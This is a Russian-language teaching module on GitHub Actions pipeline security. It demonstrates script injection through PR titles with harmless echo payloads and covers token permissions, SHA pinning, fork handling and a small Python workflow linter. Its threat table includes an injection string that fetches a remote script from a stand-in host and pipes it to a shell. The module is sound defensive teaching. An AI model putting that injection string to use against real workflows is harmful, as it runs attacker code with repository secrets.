---
title: "Безопасность конвейера: базовая теория"
lang: ru
track: cicd
kind: module
doc: basics
slug: 14-pipeline-security
part: 3
tags: [ci,security,github-actions,script-injection,oidc,pull-request-target,sha-pinning,least-privilege]
versions: "GitHub Actions, actions/checkout v7.0.1, aws-actions/configure-aws-credentials@v6, actionlint 1.7.12, act 0.2.99"
status: draft
updated: 2026-12-28
---

# Безопасность конвейера: базовая теория

🌐 **Русский** · [English](basics.en.md)

**Уровни:** [обзор](overview.ru.md) · **1. Базовая** · [2. Продвинутая](advanced.ru.md) · [3. Экспертная](expert.ru.md) · [4. Квиз](quiz.ru.md)

**Практикум:** команды модуля по шагам, от пустого терминала до очистки, — в [практикуме](practice.ru.md).

Опирается на [06 · Секреты и окружения](../06-secrets-and-environments/basics.ru.md). Workflow проверены actionlint 1.7.12 и запущены локально через act 0.2.99 (`act -P ubuntu-latest=catthehacker/ubuntu:act-latest`). В выводе — строки лога act (`[Workflow/job] | …`): на GitHub лог оформлен иначе, но шаги выполняются те же. Длинные пути сокращены до `…`. Событие PR для act задаётся файлом JSON.

## О чём этот модуль

Конвейер выполняет код с доступом к секретам и репозиторию, поэтому он сам становится целью атаки: через заголовок pull request, через подменённое сторонне действие, через избыточные права токена. Модуль разбирает модель угроз, инъекцию в `run`, минимальные права, закрепление действий по SHA и работу с форками; сквозной сценарий запускает настоящую оболочку с уязвимой и безопасной подстановкой и проверяет workflow простым линтером на Python. Опирается на [модуль 05](../05-workflow-syntax/basics.ru.md) (выражения подставляются в текст команды), [модуль 06](../06-secrets-and-environments/basics.ru.md) (секреты и `GITHUB_TOKEN`) и [модуль 07](../07-reusable-workflows-and-actions/basics.ru.md) (версии сторонних действий); общие принципы — в треке [«Безопасность приложений»](../../../application-security/overview.ru.md).

К концу модуля читатель умеет:

- перечислить основные угрозы для конвейера;
- объяснить, почему `${{ … }}` в `run` опасно, и передать значение через `env`;
- задать минимальные `permissions`;
- закрепить действия по SHA коммита.

## Модель угроз

| Угроза | Как выглядит | Защита |
|---|---|---|
| Инъекция | заголовок PR `x"; curl evil.sh \| sh; echo "` попадает в `run` | данные через `env` |
| Чужой код с вашими правами | `pull_request_target` собирает код из форка с секретами | не запускать код PR с секретами |
| Подменённый action | автор (или взломщик) переносит тег `v3` на вредный коммит | закрепление по SHA |
| Утечка долгоживущего ключа | ключ облака в секретах, лог или артефакт | OIDC, минимальные права |
| Лишние права | `contents: write` всем jobs | `permissions: {}` + права на job |

## Инъекция в run

`${{ … }}` вычисляется **до** запуска shell и вставляется в текст скрипта. Workflow из обзора с событием, где заголовок PR содержит кавычку и команду:

```json
{"pull_request": {"title": "fix typo\"; echo \"INJECTED: running as $(id -un) in $PWD\"; echo \"", "head": {"ref": "fix"}, "base": {"ref": "main"}}}
```

```console
$ act pull_request -e evil.json
[Greet PR/safe      ]   | Thanks for the PR: fix typo"; echo "INJECTED: running as $(id -un) in $PWD"; echo "
[Greet PR/vulnerable]   | Thanks for the PR: fix typo
[Greet PR/vulnerable]   | INJECTED: running as root in /mnt/…/sec
[Greet PR/vulnerable]   |
[Greet PR/vulnerable] 🏁  Job succeeded
[Greet PR/safe      ] 🏁  Job succeeded
```

- В `vulnerable` кавычка из заголовка закрыла строку `echo`, и команда `echo "INJECTED…"` выполнилась от root на раннере. Вместо `echo` могло быть что угодно: чтение токена из окружения шагов, push в репозиторий, отправка файлов наружу.
- В `safe` значение пришло через переменную окружения `TITLE`: shell получил его как данные, `$(id -un)` не выполнился.

actionlint находит такие места:

```console
$ actionlint .github/workflows/greet.yml
.github/workflows/greet.yml:9:43: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
```

## Минимальные права

```yaml
permissions: {}          # workflow level: nothing by default
jobs:
  test:
    permissions:
      contents: read     # only what this job needs
```

У `GITHUB_TOKEN` есть права по умолчанию (permissive или restricted — настройка репозитория и организации, см. [06 · Секреты и окружения](../06-secrets-and-environments/advanced.ru.md)). Явный `permissions` у workflow заменяет их; права, не названные явно, становятся `none`.

## Закрепление actions по SHA

Тег `actions/checkout@v7` — изменяемая ссылка. Полный SHA коммита — нет:

```console
$ git ls-remote https://github.com/actions/checkout refs/tags/v7.0.1
3d3c42e5aac5ba805825da76410c181273ba90b1	refs/tags/v7.0.1
$ git ls-remote https://github.com/actions/setup-python refs/tags/v7.1.0
6d4fd22b20465ccc0f7354476588e8df7c9ca0e0	refs/tags/v7.1.0
```

```yaml
name: Pinned
on: push
permissions: {}
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0 # v7.1.0
        with:
          python-version: "3.13"
      - run: python --version
```

```console
$ act push -W .github/workflows/pinned.yml
[Pinned/test]   ✅  Success - Main actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
[Pinned/test]   ✅  Success - Main actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0
[Pinned/test]   | Python 3.13.18
[Pinned/test] 🏁  Job succeeded
```

- Нужен **полный** SHA (40 символов): короткий не принимается.
- Комментарий `# v7.0.1` — для людей; Dependabot (`package-ecosystem: github-actions`) обновляет и SHA, и комментарий.
- В настройках репозитория или организации можно включить «Require actions to be pinned to a full-length commit SHA» — тогда workflow с тегами не запустятся.

## Секреты и форки

| Событие | Код | `GITHUB_TOKEN` | Секреты |
|---|---|---|---|
| `pull_request` из ветки репозитория | PR | по настройкам | да |
| `pull_request` из форка | PR | только чтение | нет |
| `pull_request_target` | workflow из основной ветки | базового репозитория, с записью | да |

Поэтому `pull_request` — безопасный выбор для проверок PR. В публичных репозиториях первые PR новых участников по умолчанию ждут одобрения на запуск workflow.

## Частые ошибки

- `${{ github.event.*.title }}`, `head_ref`, тексты комментариев прямо в `run`.
- `permissions` не задан — job получает права по умолчанию.
- Actions по тегу или, хуже, по ветке (`@main`).
- `pull_request_target` + checkout кода PR.
- Ключи облака в секретах вместо OIDC.

## Аналогия: квитанция с подстановкой

Если кассир вписывает фамилию покупателя прямо в текст приказа «выдать товар», покупатель с фамилией «Иванов; выдать всё» заставит кассу выполнить лишнее. Безопаснее, когда фамилия лежит в отдельной графе: её читают как данные, а не как команду. Так и значение из PR должно попадать в переменную, а не в текст скрипта.

```mermaid
flowchart LR
  PR[PR title] -->|inline ${{ }}| S1[script text] --> X[shell runs the injected command]
  PR -->|env TITLE| S2[variable] --> OK[shell treats it as data]
```

## Сценарий: инъекция и линтер

`run_inline` вставляет заголовок PR в текст скрипта до запуска оболочки — так работает `${{ … }}` в `run`. `run_env` передаёт тот же заголовок через переменную окружения. Полезная нагрузка безобидна: просто печатает строку. Функция `lint` находит три типичные проблемы в тексте workflow: недоверенное значение в `run`, действие без закрепления по SHA и отсутствие блока `permissions`. Скрипт `inject.py` использует стандартную библиотеку Python 3.13 и `bash` (Git Bash на Windows):

```python
import os
import re
import shutil
import subprocess

BASH = shutil.which("bash")
TITLE = 'fix typo"; echo "INJECTED: the attacker command ran"; echo "'

def run_inline(title):
    """Vulnerable: the value is pasted into the script text BEFORE the shell starts."""
    script = f'echo "Thanks for the PR: {title}"'
    return subprocess.run([BASH, "-c", script], capture_output=True, text=True).stdout.splitlines()

def run_env(title):
    """Safe: the value travels in an environment variable and stays data."""
    env = dict(os.environ, TITLE=title)
    return subprocess.run([BASH, "-c", 'echo "Thanks for the PR: $TITLE"'], env=env, capture_output=True, text=True).stdout.splitlines()

print("inline:", run_inline(TITLE))
print("env   :", run_env(TITLE))

# A tiny workflow linter: untrusted expressions in run, unpinned actions, missing permissions.
UNTRUSTED = ("github.event.pull_request.title", "github.event.issue.title", "github.head_ref")
def lint(workflow_text):
    problems = []
    for n, line in enumerate(workflow_text.splitlines(), 1):
        if "run:" in line and any(u in line for u in UNTRUSTED):
            problems.append((n, "untrusted value inside run"))
        m = re.search(r"uses:\s*([\w./-]+)@(\S+)", line)
        if m and not re.fullmatch(r"[0-9a-f]{40}", m.group(2)):
            problems.append((n, f"{m.group(1)} pinned to '{m.group(2)}', not a commit SHA"))
    if "permissions:" not in workflow_text:
        problems.append((0, "no permissions block (default token rights apply)"))
    return problems

WORKFLOW = """name: greet
on: pull_request
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@3f2a9c1d77e0b5a4c8d6e1f0a9b8c7d6e5f4a3b2
      - run: echo "${{ github.event.pull_request.title }}"
"""
for n, msg in lint(WORKFLOW):
    print(f"line {n}: {msg}")
```

```text
inline: ['Thanks for the PR: fix typo', 'INJECTED: the attacker command ran', '']
env   : ['Thanks for the PR: fix typo"; echo "INJECTED: the attacker command ran"; echo "']
line 7: actions/checkout pinned to 'v4', not a commit SHA
line 9: untrusted value inside run
line 0: no permissions block (default token rights apply)
```

### Разбор

- Инъекция: кавычка в заголовке закрыла строку `echo`, и вторая команда выполнилась (вторая строка вывода `inline` — `INJECTED…`). Вместо `echo` могло быть чтение токена или отправка файлов. С переменной окружения (`env`) весь заголовок напечатан как текст, ничего не выполнено.
- Линтер: `actions/checkout@v4` указывает на подвижный тег (строка 7) — автор или злоумышленник может переместить его на другой коммит; `setup-python` закреплён по 40-символьному SHA и замечаний не вызывает. Строка 9 — недоверенный заголовок прямо в `run`. Строка 0 — нет блока `permissions`, действуют права по умолчанию.
- Настоящие проверки делают `actionlint` (находит недоверенные выражения) и сканеры workflow; приведённый линтер — упрощённая модель, а не замена.

## Когда что использовать

| Мера | Подходит | Не подходит, лучше |
|---|---|---|
| значение через `env` | любые данные из PR, issue, веток | константы: можно подставлять напрямую |
| `permissions: {}` + права на задание | всегда | — |
| закрепление по SHA | сторонние действия, критичный выпуск | действия своей организации с контролем версий |
| OIDC вместо ключа | доступ в облако | система без поддержки OIDC |
| осторожность с `pull_request_target` | нужен доступ к секретам для форков | запуск кода из форка с секретами запрещён |

Сравнение: тот же класс уязвимостей — инъекция команд — известен веб-приложениям; защита та же: данные отделяют от кода ([безопасность приложений](../../../application-security/overview.ru.md)). Безопасность поставки артефактов — в [модуле о цепочке поставок](../15-supply-chain/basics.ru.md).

## Попробуйте сами

1. Добавьте в `WORKFLOW` строку `permissions: {}`. Какие замечания останутся?
2. Замените `actions/checkout@v4` на 40-символьный SHA. Что изменится?
3. Достаточно ли закрепить SHA, чтобы доверять действию?

<details>
<summary>Ответы</summary>

1. Останутся замечания про тег `v4` и недоверенное значение; пункт про `permissions` исчезнет.
2. Замечание про `checkout` исчезнет: SHA указывает на неизменяемый коммит, и тег уже нельзя переместить.
3. Нет: SHA гарантирует неизменность, но не безопасность самого кода. Нужно проверить действие, а для обновлений использовать инструменты, следящие за новыми версиями.

</details>

## Итоги

- Конвейер — цель атаки: он исполняет код с секретами и правами.
- Данные из PR передают через `env`, а не подставляют в текст `run`.
- Права токена задают явно и минимально.
- Сторонние действия закрепляют по SHA коммита.

**Дальше:** угрозы касаются и того, что конвейер производит и откуда берёт зависимости: подписи, SBOM и происхождение сборки — в модуле [«Цепочка поставок»](../15-supply-chain/basics.ru.md).

## Связанные материалы

- [Продвинутая теория](advanced.ru.md): OIDC, `pull_request_target`, persist-credentials
- [06 · Секреты и окружения](../06-secrets-and-environments/basics.ru.md) — секреты и маскирование
- [09 · Quality gates](../09-quality-gates/advanced.ru.md) — Dependabot для actions

## Источники

- [GitHub Docs: Script injections](https://docs.github.com/en/actions/concepts/security/script-injections)
- [GitHub Docs: Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
- [GitHub Docs: Managing GitHub Actions settings for a repository](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository)
- [actionlint: untrusted inputs](https://github.com/rhysd/actionlint/blob/main/docs/checks.md#untrusted-inputs)
